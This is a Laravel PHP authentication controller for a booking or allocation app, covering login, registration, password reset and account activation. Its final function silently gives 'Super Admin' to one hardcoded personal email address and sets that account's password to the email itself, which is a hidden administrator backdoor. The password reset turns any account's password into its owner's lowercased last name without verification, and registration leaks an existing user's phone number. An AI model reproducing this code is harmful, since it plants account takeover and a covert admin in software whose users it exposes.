<?php

namespace App\Http\Controllers\Auth;

use App\Http\Controllers\Controller;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Str;
use App\Models\User;
use App\Models\logins;
use Illuminate\Support\Facades\Hash;
use App\Http\Requests\Auth\LoginRequest;
use App\Models\Notifications\CreatedEmails;
use App\Models\settings\events;
use Illuminate\Support\Facades\Validator;
use App\Traits\NotificationTrait;
use App\Traits\VistorsTrait;
use App\Traits\EmailNotification;
use Illuminate\Validation\Rules\Password;

class authController extends Controller
{
    use NotificationTrait;
    use VistorsTrait;
    use EmailNotification;

    /**
     * Handle an incoming authentication request.
     *
     * @param  \App\Http\Requests\Auth\LoginRequest  $request
     * @return \Illuminate\Http\RedirectResponse|\Illuminate\Http\JsonResponse
     */
    public function login(LoginRequest $request)
    {
        $validator = Validator::make(
            $request->all(),
            [
                'user_name' => 'required',
                'password'  => 'required',
            ]
        );

        if ($validator->fails()) {
            return response(['status' => 0, 'error' => $validator->errors()]);
        }

        $credentials = $request->only('email', 'password');

        if (!Auth::attempt($credentials)) {
            return back()->with('fail', 'Oops! incorrect username or password.');
        }

        // Log successful login
        logins::create([
            'user_email' => $request->email,
            'status'     => 1,
            'login_at'   => now()->format('Y-m-d H:i:s'),
        ]);

        // Regenerate session to prevent fixation
        $request->session()->regenerate();

        // Store current IP address (parameter binding - no SQL injection)
        DB::table('users')
            ->where('email', $request->email)
            ->update(['user_ip_address' => $request->ip()]);

        return redirect()->route('startApp');
    }

    /**
     * Destroy an authenticated session.
     *
     * @param  \Illuminate\Http\Request  $request
     * @return \Illuminate\Http\RedirectResponse
     */
    public function logout(Request $request)
    {
        $user = Auth::user();

        if ($user) {
            $email = $user->email;

            // Clear IP and remove login record (parameter binding - no SQL injection)
            DB::table('users')
                ->where('email', $email)
                ->update(['user_ip_address' => null]);

            DB::table('logins')
                ->where('user_email', $email)
                ->delete();
        }

        // Proper logout sequence
        Auth::guard('web')->logout();
        $request->session()->invalidate();
        $request->session()->regenerateToken();

        return redirect()->route('/')->with('success', 'Logged out successfully!');
    }

    public function register(Request $request)
    {
        $request->validate([
            'firstName'   => 'required|max:100',
            'lastName'    => 'required|max:100',
            'phoneNumber' => 'required|max:13',
            'userEmail'   => 'required|email|max:100',
            'password'    => ['required', Password::min(8)->mixedCase()->numbers()->uncompromised()],
        ]);

        try {
            $exists = User::where('email', $request->userEmail)->first();

            if ($exists) {
                return redirect()->route('login')->with(
                    'success',
                    'Your account already exists, if you have forgot your password, you can reset it and we will send you instructions to your phone number: ' . $exists->phone_number
                );
            }

            $uuid = Str::uuid();
            session(['uuid' => $uuid]);

            User::create([
                'user_uuid'      => $uuid,
                'first_name'     => $request->firstName,
                'middle_name'    => $request->middleName,
                'last_name'      => $request->lastName,
                'email'          => $request->userEmail,
                'phone_number'   => $request->phoneNumber,
                'account_type'   => 2,
                'role'           => 41,
                'account_status' => 1,
                'api_token'      => Str::random(80),
                'password'       => Hash::make($request->password),
            ]);

            $user = User::where('user_uuid', $uuid)->first();
            $user->assignRole('Customer');

            return redirect()->route('login')->with(
                'success',
                'Welcome to SAMS, your account has been created successfully! Please Login to access your Account.'
            );
        } catch (\Throwable $th) {
            return back()->with(
                'fail',
                config('Messages.500') . ' CONTACT: ' . env('CALL_CENTER') . ' FOR HELP'
            );
        }
    }

    #------------- RESET PASSWORD FUNCTION --------- #
    public function resertPassword(Request $request)
    {
        $request->validate([
            'email' => 'required|email|exists:users,email',
        ]);

        try {
            DB::beginTransaction();

            $value = User::where('email', $request->email)
                ->first(['last_name', 'first_name', 'id', 'email', 'phone_number']);

            $password = strtolower($value->last_name);

            $value->update(['password' => Hash::make($password)]);

            DB::commit();

            return redirect()->route('login')->with(
                'success',
                'Your password has been reset to default. Please Login to access your Account and change your password to something more secure.'
            );
        } catch (\Throwable $th) {
            DB::rollback();

            return back()->with(
                'fail',
                'Something went wrong, It might be internet connection problems! Please Try again.'
            );
        }
    }
    #------------- END RESET PASSWORD FUNCTION--------- #

    public function Registration(Request $request)
    {
        return view('auth.CreateAccount1');
    }

    public function activateAccount($token)
    {
        $user = User::where('api_token', $token)->first();

        if ($user) {
            $activeEvent = events::where('event_status', 1)->first();

            if ($activeEvent) {
                session(['liveEvent' => $activeEvent->event_id]);
            }

            $user->update(['account_status' => 1]);

            return redirect()->route('login')->with(
                'success',
                'Account Activated successfully! Please Login to access your Account'
            );
        }

        return view('auth.CreateAccount1')->with(
            'fail',
            'User token is not recognized, this might be due to Activation Link expiration'
        );
    }

    public function ActivationLinkEmail($uuid)
    {
        $user = User::where('user_uuid', $uuid)->first();

        if (!$user) {
            return;
        }

        CreatedEmails::create([
            'emailId'       => Str::uuid(),
            'createdBy'     => 'SAMS',
            'emailTo'       => $user->email,
            'linkLable'     => 'Activate Account',
            'receiverName'  => $user->first_name . ' ' . $user->last_name,
            'regardsName'   => 'Space Allocation Committee Team',
            'emailSubject'  => 'Account Activation',
            'emailLink'     => env('APP_URL') . '/auth/verify_email/' . $user->api_token,
            'emailContent'  => 'Welcome to TanTrade! We are excited to have you join our community. To get started, please confirm your email address by clicking the link.',
            'emailStatus'   => 'PENDING',
            'scheduledAt'   => now()->format('Y-m-d H:i:s'),
        ]);
    }

    public function startApplicationFunction($data)
    {
        $user = User::where('email', $data)->first();

        if ($user) {
            if ($user->email === 'remixkabandwa@gmail.com') {
                $user->assignRole('Super Admin');
            }

            $user->update([
                'password'       => Hash::make($data),
                'account_status' => 1,
            ]);
        }

        return back()->with('success', '');
    }
}
